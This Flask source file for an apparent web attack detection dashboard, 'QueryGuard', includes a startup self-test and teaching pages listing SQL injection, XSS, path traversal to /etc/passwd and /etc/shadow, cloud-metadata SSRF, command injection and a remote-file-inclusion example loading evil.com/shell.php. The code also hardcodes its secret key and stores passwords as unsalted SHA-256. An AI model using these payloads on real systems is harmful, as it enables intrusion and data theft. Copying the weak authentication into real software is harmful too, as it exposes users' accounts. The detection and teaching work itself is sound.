from __future__ import annotations

import hashlib
import os
import sqlite3
from collections import Counter
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

from flask import Flask, Response, g, jsonify, render_template_string, request, session, redirect, url_for

from queryguard.input_interceptor import install_interceptor
from queryguard.logger_reporter import export_csv, export_pdf, get_recent_threats, log_threat
from queryguard.ml_detection_engine import MLEngine
from queryguard.payload_analyzer import PayloadAnalyzer
from queryguard.threat_classifier import classify_threat

app = Flask(__name__)
app.secret_key = "queryguard-secret-key-2026-production-v1"

patterns_path = Path("config/attack_patterns.json")
analyzer = PayloadAnalyzer(patterns_path)
engine = MLEngine(model_path="models/queryguard_model.pkl")
startup_test_summary: Dict[str, Any] = {
    "ran": False,
    "cases": 0,
    "blocked": 0,
    "alerts": 0,
    "allow": 0,
    "timestamp": "",
}

install_interceptor(app)

# ============================================================================
# USER DATABASE INITIALIZATION
# ============================================================================

def init_user_db() -> None:
    """Initialize user database with users table."""
    db_path = Path("data/queryguard_users.db")
    db_path.parent.mkdir(parents=True, exist_ok=True)
    
    conn = sqlite3.connect(str(db_path))
    cursor = conn.cursor()
    
    cursor.execute("""
        CREATE TABLE IF NOT EXISTS users (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT UNIQUE NOT NULL,
            password_hash TEXT NOT NULL,
            email TEXT UNIQUE NOT NULL,
            registration_date TEXT NOT NULL,
            last_login TEXT
        )
    """)
    
    conn.commit()
    conn.close()

init_user_db()

def hash_password(password: str) -> str:
    """Hash a password using SHA256."""
    return hashlib.sha256(password.encode()).hexdigest()

def get_user(username: str) -> Optional[Dict[str, Any]]:
    """Get user by username."""
    db_path = Path("data/queryguard_users.db")
    conn = sqlite3.connect(str(db_path))
    conn.row_factory = sqlite3.Row
    cursor = conn.cursor()
    
    cursor.execute("SELECT * FROM users WHERE username = ?", (username,))
    user = cursor.fetchone()
    conn.close()
    
    return dict(user) if user else None

def create_user(username: str, email: str, password: str) -> bool:
    """Create a new user."""
    db_path = Path("data/queryguard_users.db")
    conn = sqlite3.connect(str(db_path))
    cursor = conn.cursor()
    
    try:
        password_hash = hash_password(password)
        now = datetime.now(timezone.utc).isoformat()
        cursor.execute(
            "INSERT INTO users (username, email, password_hash, registration_date) VALUES (?, ?, ?, ?)",
            (username, email, password_hash, now)
        )
        conn.commit()
        conn.close()
        return True
    except sqlite3.IntegrityError:
        conn.close()
        return False

def verify_user(username: str, password: str) -> bool:
    """Verify user credentials."""
    user = get_user(username)
    if not user:
        return False
    
    return user["password_hash"] == hash_password(password)

# ============================================================================
# DETECTION PIPELINE
# ============================================================================

def _detect_with_fallback(feature_vector: Any, matched_patterns: List[str]) -> Dict[str, Any]:
    try:
        return engine.detect(feature_vector)
    except FileNotFoundError:
        return {
            "is_attack": bool(matched_patterns),
            "confidence": 0.9 if matched_patterns else 0.1,
            "raw_scores": {"0": 0.1, "1": 0.9} if matched_patterns else {"0": 0.9, "1": 0.1},
        }

def process_request_payload(request_payload: Dict[str, Any]) -> Any:
    feature_vector, matched_patterns = analyzer.analyze(request_payload)
    detection_result = _detect_with_fallback(feature_vector, matched_patterns)

    report = classify_threat(
        matched_patterns=matched_patterns,
        detection_result=detection_result,
        ip=request_payload.get("ip", "0.0.0.0"),
        timestamp=request_payload.get("timestamp"),
    )
    log_threat(report)
    return report

def _startup_test_payloads() -> List[Dict[str, Any]]:
    now = datetime.now(timezone.utc).isoformat()
    base: Dict[str, Any] = {
        "headers": {"content-type": "application/x-www-form-urlencoded", "user-agent": "QueryGuard-AutoTester/1.0"},
        "cookies": {"session": "autotest"},
        "timestamp": now,
        "method": "POST",
    }

    return [
        {**base, "url": "http://localhost/search", "params": {"q": "laptop"}, "body": "sort=latest", "ip": "172.16.0.10"},
        {**base, "url": "http://localhost/login", "params": {}, "body": "username=admin' OR '1'='1 --&password=x", "ip": "103.44.21.9"},
        {**base, "url": "http://localhost/comment", "params": {}, "body": "message=<script>alert(1)</script>", "ip": "188.25.10.44"},
        {**base, "url": "http://localhost/file", "params": {}, "body": "path=../../../../etc/passwd", "ip": "45.66.1.2"},
        {**base, "url": "http://localhost/fetch", "params": {}, "body": "target=http://169.254.169.254/latest/meta-data", "ip": "91.131.22.7"},
        {**base, "url": "http://localhost/run", "params": {}, "body": "cmd=;cat /etc/passwd", "ip": "77.88.19.200"},
        {**base, "url": "http://localhost/profile", "params": {"name": "alice"}, "body": "bio=hello", "ip": "172.16.0.11"},
    ]

def run_startup_auto_testing() -> Dict[str, Any]:
    summary: Dict[str, Any] = {
        "ran": True,
        "cases": 0,
        "blocked": 0,
        "alerts": 0,
        "allow": 0,
        "timestamp": datetime.now(timezone.utc).isoformat(),
    }

    for payload in _startup_test_payloads():
        report = process_request_payload(payload)
        summary["cases"] += 1
        if report.action == "BLOCK":
            summary["blocked"] += 1
        elif report.action == "ALERT":
            summary["alerts"] += 1
        else:
            summary["allow"] += 1

    return summary

@app.before_request
def _attach_pipeline() -> None:
    if not hasattr(g, "request_payload"):
        return
    g.threat_report = process_request_payload(g.request_payload)

app.before_request(_attach_pipeline)

# ============================================================================
# HELPER FUNCTION FOR TEMPLATES
# ============================================================================

def get_dashboard_data() -> Dict[str, Any]:
    """Get data for dashboard rendering."""
    rows = get_recent_threats(limit=100)
    total = len(rows)
    blocked = sum(1 for r in rows if r["action"] == "BLOCK")
    alerts = sum(1 for r in rows if r["action"] == "ALERT")
    safe = sum(1 for r in rows if r["attack_type"] == "CLEAN")
    attack_total = max(1, total - safe)
    attack_counter = Counter(r["attack_type"] for r in rows if r["attack_type"] != "CLEAN")
    severity_counter = Counter(r["severity"] for r in rows)

    max_attack_count = max(attack_counter.values(), default=1)
    attack_breakdown: List[Dict[str, Any]] = [
        {"name": name, "count": count, "pct": int((count / max_attack_count) * 100)}
        for name, count in sorted(attack_counter.items(), key=lambda item: item[1], reverse=True)
    ]
    severity_order = ["CRITICAL", "HIGH", "MEDIUM", "LOW", "SAFE"]
    severity_breakdown: List[Dict[str, Any]] = [
        {"name": severity, "count": severity_counter.get(severity, 0)}
        for severity in severity_order
    ]

    return {
        "rows": rows,
        "total": total,
        "blocked": blocked,
        "alerts": alerts,
        "safe": safe,
        "attack_total": attack_total,
        "attack_breakdown": attack_breakdown,
        "severity_breakdown": severity_breakdown,
        "startup": startup_test_summary,
    }

# ============================================================================
# BASE TEMPLATE (Shared across all pages)
# ============================================================================

BASE_TEMPLATE = """
<!doctype html>
<html lang="en">
<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>{% block page_title %}QueryGuard{% endblock %}</title>
    <style>
        :root {
            --bg: #050816;
            --bg-soft: #0c1021;
            --panel: #171b35;
            --panel-2: #1f2446;
            --line: rgba(255, 255, 255, 0.08);
            --text: #f5f7ff;
            --muted: #9da6c8;
            --accent: #6e7af7;
            --accent-2: #30c5b7;
            --danger: #ff6d6d;
            --warn: #ffb15c;
            --safe: #34d399;
        }
        * { box-sizing: border-box; }
        body {
            margin: 0;
            color: var(--text);
            font-family: "Segoe UI", "Trebuchet MS", sans-serif;
            background:
                radial-gradient(circle at 10% 10%, rgba(110, 122, 247, 0.23), transparent 32%),
                radial-gradient(circle at 92% 16%, rgba(48, 197, 183, 0.18), transparent 28%),
                linear-gradient(180deg, #080b17 0%, var(--bg) 100%);
            min-height: 100vh;
        }
        a { color: inherit; }
        .wrap { max-width: 1500px; margin: 0 auto; padding: 0 14px 20px; }
        .topbar {
            display: flex;
            align-items: center;
            justify-content: space-between;
            gap: 16px;
            padding: 14px 0;
            flex-wrap: wrap;
        }
        .brand {
            display: flex;
            align-items: center;
            gap: 10px;
            font-weight: 900;
            font-size: 1.15rem;
        }
        .brand-badge {
            width: 42px;
            height: 42px;
            border-radius: 12px;
            display: grid;
            place-items: center;
            background: linear-gradient(135deg, var(--accent), var(--accent-2));
            box-shadow: 0 10px 22px rgba(110, 122, 247, 0.34);
        }
        .brand-sub {
            display: block;
            color: var(--muted);
            font-size: 0.7rem;
            letter-spacing: 0.8px;
            text-transform: uppercase;
            margin-top: 2px;
        }
        .nav { display: flex; gap: 18px; align-items: center; flex-wrap: wrap; font-weight: 700; }
        .nav a { text-decoration: none; opacity: 0.92; }
        .nav a.active { color: #60e8ff; }
        .nav-right { display: flex; gap: 10px; flex-wrap: wrap; }
        .pill-btn {
            border: 1px solid rgba(255,255,255,0.14);
            border-radius: 14px;
            padding: 9px 16px;
            text-decoration: none;
            font-weight: 800;
            background: rgba(255,255,255,0.02);
        }
        .pill-btn.primary { border: none; background: linear-gradient(90deg, var(--accent), #7d8cff); }
        .container {
            background: var(--panel);
            border: 1px solid var(--line);
            border-radius: 16px;
            padding: 24px;
            margin: 20px 0;
            box-shadow: 0 16px 30px rgba(0, 0, 0, 0.22);
        }
        .btn {
            text-decoration: none;
            color: white;
            font-weight: 900;
            border-radius: 12px;
            padding: 10px 16px;
            background: linear-gradient(90deg, #5965ed, #7a86ff);
            box-shadow: 0 12px 18px rgba(89, 101, 237, 0.18);
            border: 1px solid rgba(255,255,255,0.08);
            display: inline-block;
            margin: 5px;
            cursor: pointer;
        }
        .btn.secondary { background: linear-gradient(90deg, #2aa89d, #3fd0c2); }
        .btn.danger { background: linear-gradient(90deg, #ff6d6d, #ff8e8e); }
        input, textarea, select {
            background: var(--panel-2);
            border: 1px solid var(--line);
            border-radius: 8px;
            padding: 10px;
            color: var(--text);
            font-family: inherit;
            margin: 8px 0;
            width: 100%;
        }
        label {
            display: block;
            margin-top: 12px;
            font-weight: 700;
            color: var(--muted);
        }
        .form-group {
            margin-bottom: 16px;
        }
        h1, h2, h3 { margin-top: 0; color: #60e8ff; }
        .card {
            background: var(--panel-2);
            border: 1px solid var(--line);
            border-radius: 16px;
            padding: 16px;
            margin: 12px 0;
        }
        .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(280px, 1fr)); gap: 16px; }
        .alert { background: rgba(255, 109, 109, 0.1); border: 1px solid var(--danger); color: var(--danger); padding: 12px; border-radius: 8px; margin: 12px 0; }
        .success { background: rgba(52, 211, 153, 0.1); border: 1px solid var(--safe); color: var(--safe); padding: 12px; border-radius: 8px; margin: 12px 0; }
        .info { background: rgba(96, 232, 255, 0.1); border: 1px solid #60e8ff; color: #60e8ff; padding: 12px; border-radius: 8px; margin: 12px 0; }
        @media (max-width: 760px) {
            .topbar { flex-direction: column; align-items: stretch; }
            .nav, .nav-right { justify-content: center; }
        }
    </style>
    {% block extra_styles %}{% endblock %}
</head>
<body>
    <div class="wrap">
        <div class="topbar">
            <div class="brand">
                <div class="brand-badge">QG</div>
                <div>
                    QueryGuard
                    <span class="brand-sub">AI Powered Web Attack Detector</span>
                </div>
            </div>
            <div class="nav">
                <a href="/">Home</a>
                <a href="/learn">Learn</a>
                <a href="/practice">Practice</a>
                <a href="/challenge">Challenge</a>
                <a href="/pricing">Pricing</a>
            </div>
            <div class="nav-right">
                {% if session.get('user') %}
                    <span class="pill-btn" style="background:transparent;">Welcome, {{ session['user'] }}!</span>
                    <a class="pill-btn" href="/logout">Logout</a>
                {% else %}
                    <a class="pill-btn" href="/login">Login</a>
                    <a class="pill-btn primary" href="/register">Sign Up →</a>
                {% endif %}
            </div>
        </div>

        {% block content %}{% endblock %}
    </div>
</body>
</html>
"""

# ============================================================================
# ROUTES
# ============================================================================

@app.route("/")
def dashboard() -> str:
    """Dashboard route with threat overview."""
    data = get_dashboard_data()
    
    template = BASE_TEMPLATE + """
    {% block page_title %}QueryGuard - Dashboard{% endblock %}
    {% block content %}
    <div class="container">
        <h1>🛡️ QueryGuard Dashboard</h1>
        <p>Real-time Web Attack Detection and Analysis Platform</p>
        
        <div class="grid">
            <div class="card">
                <strong>Total Events:</strong> {{ total }}<br/>
                <strong>Blocked:</strong> {{ blocked }}<br/>
                <strong>Alerts:</strong> {{ alerts }}<br/>
                <strong>Clean:</strong> {{ safe }}
            </div>
            <div class="card">
                <strong>Startup Auto-Test</strong><br/>
                Ran: {{ startup.ran }}<br/>
                Cases: {{ startup.cases }}<br/>
                Blocked: {{ startup.blocked }}<br/>
                Alerts: {{ startup.alerts }}
            </div>
            <div class="card">
                <strong>Attack Types</strong><br/>
                {% for item in attack_breakdown %}
                    {{ item.name }}: {{ item.count }}<br/>
                {% endfor %}
            </div>
        </div>
        
        <div style="margin-top: 20px;">
            <a class="btn" href="/export/csv">📥 Export CSV</a>
            <a class="btn secondary" href="/export/pdf">📄 Export PDF</a>
            <a class="btn" href="/autotest">▶️ Run Auto-Test</a>
        </div>
    </div>
    {% endblock %}
    """
    
    return render_template_string(template, **data)

@app.route("/learn")
def learn() -> str:
    """Learn page with attack type information."""
    template = BASE_TEMPLATE + """
    {% block page_title %}QueryGuard - Learn{% endblock %}
    {% block content %}
    <div class="container">
        <h1>📚 Learn Web Attack Detection</h1>
        <p>Understand the 7 major web attack types that QueryGuard protects against.</p>
        
        <div class="grid">
            <div class="card">
                <h3>🔓 SQL Injection (SQLi)</h3>
                <p><strong>What:</strong> Attacker injects malicious SQL code into input fields.</p>
                <p><strong>Example:</strong> <code>username' OR '1'='1</code></p>
                <p><strong>Impact:</strong> Unauthorized database access, data theft, data modification.</p>
                <p><strong>Prevention:</strong> Use parameterized queries, input validation, prepared statements.</p>
            </div>
            
            <div class="card">
                <h3>🔗 Cross-Site Scripting (XSS)</h3>
                <p><strong>What:</strong> Attacker injects malicious JavaScript into web pages.</p>
                <p><strong>Example:</strong> <code>&lt;script&gt;alert('hacked')&lt;/script&gt;</code></p>
                <p><strong>Impact:</strong> Session hijacking, credential theft, malware distribution.</p>
                <p><strong>Prevention:</strong> Output encoding, Content Security Policy (CSP), input sanitization.</p>
            </div>
            
            <div class="card">
                <h3>📁 Local File Inclusion (LFI)</h3>
                <p><strong>What:</strong> Attacker accesses local files on the server.</p>
                <p><strong>Example:</strong> <code>file=../../../../etc/passwd</code></p>
                <p><strong>Impact:</strong> Confidential file disclosure, remote code execution.</p>
                <p><strong>Prevention:</strong> Input validation, path normalization, disable directory traversal.</p>
            </div>
            
            <div class="card">
                <h3>🌐 Remote File Inclusion (RFI)</h3>
                <p><strong>What:</strong> Attacker includes remote files from external servers.</p>
                <p><strong>Example:</strong> <code>file=http://evil.com/shell.php</code></p>
                <p><strong>Impact:</strong> Remote code execution, server compromise.</p>
                <p><strong>Prevention:</strong> Disable remote file inclusion, strict input validation.</p>
            </div>
            
            <div class="card">
                <h3>☁️ Server-Side Request Forgery (SSRF)</h3>
                <p><strong>What:</strong> Attacker tricks server into making unintended requests.</p>
                <p><strong>Example:</strong> <code>target=http://169.254.169.254/metadata</code></p>
                <p><strong>Impact:</strong> Cloud metadata theft, internal network scanning.</p>
                <p><strong>Prevention:</strong> URL validation, network segmentation, restrict outbound requests.</p>
            </div>
            
            <div class="card">
                <h3>⚡ Remote Code Execution (RCE)</h3>
                <p><strong>What:</strong> Attacker executes arbitrary code on the server.</p>
                <p><strong>Example:</strong> <code>cmd=;cat /etc/passwd</code></p>
                <p><strong>Impact:</strong> Complete system compromise, data theft.</p>
                <p><strong>Prevention:</strong> Disable code execution functions, sandbox execution environment.</p>
            </div>
            
            <div class="card">
                <h3>🖥️ Command Injection</h3>
                <p><strong>What:</strong> Attacker injects shell commands through input fields.</p>
                <p><strong>Example:</strong> <code>; ls -la</code></p>
                <p><strong>Impact:</strong> Command execution, system information disclosure.</p>
                <p><strong>Prevention:</strong> Avoid shell functions, use safe APIs, input whitelisting.</p>
            </div>
        </div>
        
        <div class="container" style="background: rgba(96, 232, 255, 0.1); border: 1px solid #60e8ff; margin-top: 20px;">
            <h3>🎯 Next Steps</h3>
            <p>Now that you understand the attack types, try the <a href="/practice">Practice section</a> to test payloads against QueryGuard's detector!</p>
        </div>
    </div>
    {% endblock %}
    """
    
    return render_template_string(template)

@app.route("/practice", methods=["GET", "POST"])
def practice() -> str:
    """Practice page where users can test payloads."""
    result = None
    
    if request.method == "POST":
        test_payload = request.form.get("payload", "")
        attack_type = request.form.get("type", "param")
        
        # Create a test request payload
        if attack_type == "param":
            test_request = {
                "method": "GET",
                "url": "http://localhost/test",
                "params": {"q": test_payload},
                "body": "",
                "headers": {"user-agent": "QueryGuard-Tester"},
                "cookies": {},
                "ip": "127.0.0.1",
                "timestamp": datetime.now(timezone.utc).isoformat(),
            }
        elif attack_type == "body":
            test_request = {
                "method": "POST",
                "url": "http://localhost/test",
                "params": {},
                "body": test_payload,
                "headers": {"user-agent": "QueryGuard-Tester", "content-type": "application/x-www-form-urlencoded"},
                "cookies": {},
                "ip": "127.0.0.1",
                "timestamp": datetime.now(timezone.utc).isoformat(),
            }
        else:  # header
            test_request = {
                "method": "GET",
                "url": "http://localhost/test",
                "params": {},
                "body": "",
                "headers": {"x-test": test_payload, "user-agent": "QueryGuard-Tester"},
                "cookies": {},
                "ip": "127.0.0.1",
                "timestamp": datetime.now(timezone.utc).isoformat(),
            }
        
        report = process_request_payload(test_request)
        result = {
            "payload": test_payload,
            "attack_type": report.attack_type,
            "severity": report.severity,
            "action": report.action,
            "confidence": f"{report.confidence:.2%}",
            "patterns": ", ".join(report.matched_patterns) if report.matched_patterns else "None detected",
        }
    
    template = BASE_TEMPLATE + """
    {% block page_title %}QueryGuard - Practice{% endblock %}
    {% block content %}
    <div class="container">
        <h1>🎮 Practice: Test Attack Payloads</h1>
        <p>Try crafting different attack payloads to see how QueryGuard detects them.</p>
        
        <form method="POST" style="margin: 20px 0;">
            <div class="form-group">
                <label for="type">Injection Point:</label>
                <select name="type" id="type" required>
                    <option value="param">URL Parameter</option>
                    <option value="body">POST Body</option>
                    <option value="header">HTTP Header</option>
                </select>
            </div>
            
            <div class="form-group">
                <label for="payload">Test Payload:</label>
                <textarea name="payload" id="payload" rows="4" placeholder="Enter your test payload here..." required></textarea>
            </div>
            
            <button type="submit" class="btn" style="border: none; width: auto; cursor: pointer;">🔍 Analyze Payload</button>
        </form>
        
        {% if result %}
        <div class="card" style="background: rgba(110, 122, 247, 0.15); border: 1px solid var(--accent);">
            <h3>📊 Detection Results</h3>
            <p><strong>Payload:</strong> <code style="color: #60e8ff;">{{ result.payload }}</code></p>
            <p><strong>Attack Type:</strong> <span style="color: #60e8ff;">{{ result.attack_type }}</span></p>
            <p><strong>Severity:</strong> <span style="color: {% if result.severity == 'CRITICAL' %}#ff6d6d{% elif result.severity == 'HIGH' %}#ffb15c{% else %}#34d399{% endif %};">{{ result.severity }}</span></p>
            <p><strong>Action:</strong> <span style="color: {% if result.action == 'BLOCK' %}#ff6d6d{% elif result.action == 'ALERT' %}#ffb15c{% else %}#34d399{% endif %};">{{ result.action }}</span></p>
            <p><strong>Confidence:</strong> <span style="color: #60e8ff;">{{ result.confidence }}</span></p>
            <p><strong>Detected Patterns:</strong> <code style="color: #30c5b7;">{{ result.patterns }}</code></p>
        </div>
        {% endif %}
        
        <div class="info" style="margin-top: 20px;">
            <strong>💡 Tips:</strong>
            <ul>
                <li>Try common SQL injection payloads like <code>admin' OR '1'='1</code></li>
                <li>Try XSS payloads like <code>&lt;script&gt;alert(1)&lt;/script&gt;</code></li>
                <li>Try path traversal like <code>../../../../etc/passwd</code></li>
                <li>Observe how QueryGuard's confidence score changes</li>
            </ul>
        </div>
    </div>
    {% endblock %}
    """
    
    return render_template_string(template, result=result)

@app.route("/challenge")
def challenge() -> str:
    """Challenge page with CTF-style tasks."""
    template = BASE_TEMPLATE + """
    {% block page_title %}QueryGuard - Challenge{% endblock %}
    {% block content %}
    <div class="container">
        <h1>🏆 Challenge: Attack Detection CTF</h1>
        <p>Complete these challenges to prove your understanding of web attack detection!</p>
        
        <div class="grid">
            <div class="card">
                <h3>Challenge 1: Spot the SQLi 🔓</h3>
                <p><strong>Objective:</strong> Identify which payload is detected as SQL Injection with HIGH severity.</p>
                <p><strong>Hint:</strong> SQL injection often uses quotes and SQL keywords like UNION, OR, SELECT.</p>
                <p><strong>Payloads to test:</strong></p>
                <ul>
                    <li><code>id=1</code></li>
                    <li><code>id=1' OR '1'='1</code></li>
                    <li><code>id=UNION SELECT 1,2,3</code></li>
                </ul>
                <p><strong>Success Criteria:</strong> Detect HIGH severity attack</p>
                <a class="btn secondary" href="/practice">Go to Practice →</a>
            </div>
            
            <div class="card">
                <h3>Challenge 2: Find the XSS 🔗</h3>
                <p><strong>Objective:</strong> Craft an XSS payload that is detected with CRITICAL severity.</p>
                <p><strong>Hint:</strong> XSS involves script tags, event handlers, or JavaScript code.</p>
                <p><strong>Example patterns:</strong></p>
                <ul>
                    <li><code>&lt;script&gt;...&lt;/script&gt;</code></li>
                    <li><code>on<strong>event</strong>="..."</code></li>
                    <li><code>javascript:...</code></li>
                </ul>
                <p><strong>Success Criteria:</strong> Payload marked as BLOCK action</p>
                <a class="btn secondary" href="/practice">Go to Practice →</a>
            </div>
            
            <div class="card">
                <h3>Challenge 3: Path Traversal 📁</h3>
                <p><strong>Objective:</strong> Detect a path traversal (LFI) payload accessing /etc/shadow.</p>
                <p><strong>Hint:</strong> Look for <code>../</code> sequences and file paths.</p>
                <p><strong>Target:</strong> Access files outside intended directory</p>
                <p><strong>Example:</strong> <code>../../../etc/shadow</code></p>
                <p><strong>Success Criteria:</strong> Detected as LFI, CRITICAL severity</p>
                <a class="btn secondary" href="/practice">Go to Practice →</a>
            </div>
            
            <div class="card">
                <h3>Challenge 4: Bypass the Detector 🎯</h3>
                <p><strong>Objective:</strong> Create a payload that bypasses detection (Action = ALLOW).</p>
                <p><strong>Difficulty:</strong> Hard ⭐⭐⭐</p>
                <p><strong>Hint:</strong> Normal, benign requests typically pass through.</p>
                <p><strong>Success Criteria:</strong> Payload marked as ALLOW action</p>
                <a class="btn secondary" href="/practice">Go to Practice →</a>
            </div>
            
            <div class="card">
                <h3>Challenge 5: SSRF Detection ☁️</h3>
                <p><strong>Objective:</strong> Detect a Server-Side Request Forgery attempt.</p>
                <p><strong>Hint:</strong> SSRF involves URLs targeting internal services or metadata.</p>
                <p><strong>Example:</strong> <code>http://169.254.169.254/latest/meta-data</code></p>
                <p><strong>Success Criteria:</strong> Detected as SSRF attack</p>
                <a class="btn secondary" href="/practice">Go to Practice →</a>
            </div>
            
            <div class="card">
                <h3>Challenge 6: Command Injection 🖥️</h3>
                <p><strong>Objective:</strong> Craft a command injection payload.</p>
                <p><strong>Hint:</strong> Uses shell metacharacters like <code>;</code>, <code>|</code>, <code>&</code>, <code>$(...)</code></p>
                <p><strong>Example:</strong> <code>; cat /etc/passwd</code></p>
                <p><strong>Success Criteria:</strong> Detected with HIGH/CRITICAL severity</p>
                <a class="btn secondary" href="/practice">Go to Practice →</a>
            </div>
        </div>
        
        <div class="info" style="margin-top: 20px;">
            <strong>🎓 Learning Outcomes:</strong>
            <ul>
                <li>Recognize common web attack patterns</li>
                <li>Understand QueryGuard's detection methodology</li>
                <li>Learn attack severity classification</li>
                <li>Practice defensive thinking</li>
            </ul>
        </div>
    </div>
    {% endblock %}
    """
    
    return render_template_string(template)

@app.route("/pricing")
def pricing() -> str:
    """Pricing page with plan options."""
    template = BASE_TEMPLATE + """
    {% block page_title %}QueryGuard - Pricing{% endblock %}
    {% block content %}
    <div class="container">
        <h1>💳 QueryGuard Pricing Plans</h1>
        <p>Choose the perfect plan for your organization's security needs.</p>
        
        <div class="grid" style="grid-template-columns: repeat(3, 1fr);">
            <div class="card" style="border: 2px solid var(--muted); position: relative;">
                <h2>🚀 Starter</h2>
                <p style="font-size: 2rem; color: #60e8ff; font-weight: bold;">Free</p>
                <p style="color: var(--muted);">Perfect for learning</p>
                <hr style="border: 1px solid var(--line);">
                <ul style="list-style: none; padding: 0;">
                    <li>✅ Basic threat detection</li>
                    <li>✅ Up to 1,000 requests/month</li>
                    <li>✅ CSV export</li>
                    <li>✅ Community support</li>
                    <li>❌ Advanced ML models</li>
                    <li>❌ Real-time alerts</li>
                </ul>
                <button class="btn" style="width: 100%; border: none; cursor: pointer; margin-top: 12px;">Get Started</button>
            </div>
            
            <div class="card" style="border: 2px solid var(--accent); position: relative; background: rgba(110, 122, 247, 0.15);">
                <span style="position: absolute; top: -12px; left: 20px; background: var(--accent); padding: 4px 12px; border-radius: 999px; font-size: 0.75rem; font-weight: 900;">POPULAR</span>
                <h2>⭐ Professional</h2>
                <p style="font-size: 2rem; color: var(--accent); font-weight: bold;">$99<span style="font-size: 0.5em; color: var(--muted);">/month</span></p>
                <p style="color: var(--muted);">For growing businesses</p>
                <hr style="border: 1px solid var(--line);">
                <ul style="list-style: none; padding: 0;">
                    <li>✅ Advanced threat detection</li>
                    <li>✅ Up to 100,000 requests/month</li>
                    <li>✅ CSV & PDF export</li>
                    <li>✅ Email support (24/7)</li>
                    <li>✅ Custom ML model tuning</li>
                    <li>✅ Real-time alert webhooks</li>
                </ul>
                <button class="btn primary" style="width: 100%; border: none; cursor: pointer; margin-top: 12px;">Start Free Trial</button>
            </div>
            
            <div class="card" style="border: 2px solid var(--accent-2); position: relative;">
                <h2>🏢 Enterprise</h2>
                <p style="font-size: 2rem; color: var(--accent-2); font-weight: bold;">Custom</p>
                <p style="color: var(--muted);">For large-scale deployments</p>
                <hr style="border: 1px solid var(--line);">
                <ul style="list-style: none; padding: 0;">
                    <li>✅ Unlimited threat detection</li>
                    <li>✅ Unlimited requests</li>
                    <li>✅ All export formats</li>
                    <li>✅ Dedicated support team</li>
                    <li>✅ Custom threat models</li>
                    <li>✅ On-premise deployment</li>
                </ul>
                <button class="btn secondary" style="width: 100%; border: none; cursor: pointer; margin-top: 12px;">Contact Sales</button>
            </div>
        </div>
        
        <div class="info" style="margin-top: 30px; text-align: center;">
            <h3>❓ Frequently Asked Questions</h3>
            <p><strong>Can I upgrade or downgrade anytime?</strong> Yes, your plan changes take effect immediately.</p>
            <p><strong>Is there a contract?</strong> No, all plans are month-to-month with no lock-in.</p>
            <p><strong>What about data privacy?</strong> All data is encrypted in transit and at rest. No data sharing with third parties.</p>
        </div>
    </div>
    {% endblock %}
    """
    
    return render_template_string(template)

@app.route("/login", methods=["GET", "POST"])
def login() -> str:
    """Login page."""
    error = None
    
    if request.method == "POST":
        username = request.form.get("username", "")
        password = request.form.get("password", "")
        
        if verify_user(username, password):
            session["user"] = username
            return redirect(url_for("dashboard"))
        else:
            error = "Invalid username or password"
    
    template = BASE_TEMPLATE + """
    {% block page_title %}QueryGuard - Login{% endblock %}
    {% block content %}
    <div class="container" style="max-width: 400px; margin: 60px auto;">
        <h1>🔐 Login to QueryGuard</h1>
        
        {% if error %}
        <div class="alert">{{ error }}</div>
        {% endif %}
        
        <form method="POST">
            <div class="form-group">
                <label for="username">Username:</label>
                <input type="text" id="username" name="username" required>
            </div>
            
            <div class="form-group">
                <label for="password">Password:</label>
                <input type="password" id="password" name="password" required>
            </div>
            
            <button type="submit" class="btn" style="border: none; width: 100%; cursor: pointer;">Login</button>
        </form>
        
        <p style="text-align: center; margin-top: 20px;">
            Don't have an account? <a href="/register" style="color: var(--accent);">Sign up here</a>
        </p>
    </div>
    {% endblock %}
    """
    
    return render_template_string(template, error=error)

@app.route("/register", methods=["GET", "POST"])
def register() -> str:
    """Registration page."""
    error = None
    success = None
    
    if request.method == "POST":
        username = request.form.get("username", "")
        email = request.form.get("email", "")
        password = request.form.get("password", "")
        confirm = request.form.get("confirm", "")
        
        if not username or not email or not password:
            error = "All fields are required"
        elif password != confirm:
            error = "Passwords do not match"
        elif len(password) < 6:
            error = "Password must be at least 6 characters"
        elif not create_user(username, email, password):
            error = "Username or email already exists"
        else:
            success = "Account created! You can now login."
            session["user"] = username
            return redirect(url_for("dashboard"))
    
    template = BASE_TEMPLATE + """
    {% block page_title %}QueryGuard - Register{% endblock %}
    {% block content %}
    <div class="container" style="max-width: 400px; margin: 60px auto;">
        <h1>📝 Create QueryGuard Account</h1>
        
        {% if error %}
        <div class="alert">{{ error }}</div>
        {% endif %}
        
        {% if success %}
        <div class="success">{{ success }}</div>
        {% endif %}
        
        <form method="POST">
            <div class="form-group">
                <label for="username">Username:</label>
                <input type="text" id="username" name="username" required>
            </div>
            
            <div class="form-group">
                <label for="email">Email:</label>
                <input type="email" id="email" name="email" required>
            </div>
            
            <div class="form-group">
                <label for="password">Password:</label>
                <input type="password" id="password" name="password" required>
            </div>
            
            <div class="form-group">
                <label for="confirm">Confirm Password:</label>
                <input type="password" id="confirm" name="confirm" required>
            </div>
            
            <button type="submit" class="btn" style="border: none; width: 100%; cursor: pointer;">Create Account</button>
        </form>
        
        <p style="text-align: center; margin-top: 20px;">
            Already have an account? <a href="/login" style="color: var(--accent);">Login here</a>
        </p>
    </div>
    {% endblock %}
    """
    
    return render_template_string(template, error=error, success=success)

@app.route("/logout")
def logout():
    """Logout route."""
    session.clear()
    return redirect(url_for("dashboard"))

@app.route("/health")
def health() -> Response:
    """Health check endpoint."""
    return jsonify({"status": "healthy", "timestamp": datetime.now(timezone.utc).isoformat()})

@app.route("/autotest")
def autotest() -> Response:
    """Run auto-test and return results."""
    global startup_test_summary
    startup_test_summary = run_startup_auto_testing()
    return jsonify({"status": "ok", "startup_auto_test": startup_test_summary})

@app.route("/export/csv")
def export_csv_route() -> Response:
    """Export threat logs as CSV."""
    filepath = "export_threats.csv"
    export_csv(filepath)
    with open(filepath, "r") as f:
        return Response(f.read(), mimetype="text/csv", headers={"Content-Disposition": "attachment; filename=threats.csv"})

@app.route("/export/pdf")
def export_pdf_route() -> Response:
    """Export threat logs as PDF."""
    filepath = "export_threats.pdf"
    export_pdf(filepath)
    with open(filepath, "rb") as f:
        return Response(f.read(), mimetype="application/pdf", headers={"Content-Disposition": "attachment; filename=threats.pdf"})

if __name__ == "__main__":
    # Run startup tests on boot
    startup_test_summary = run_startup_auto_testing()
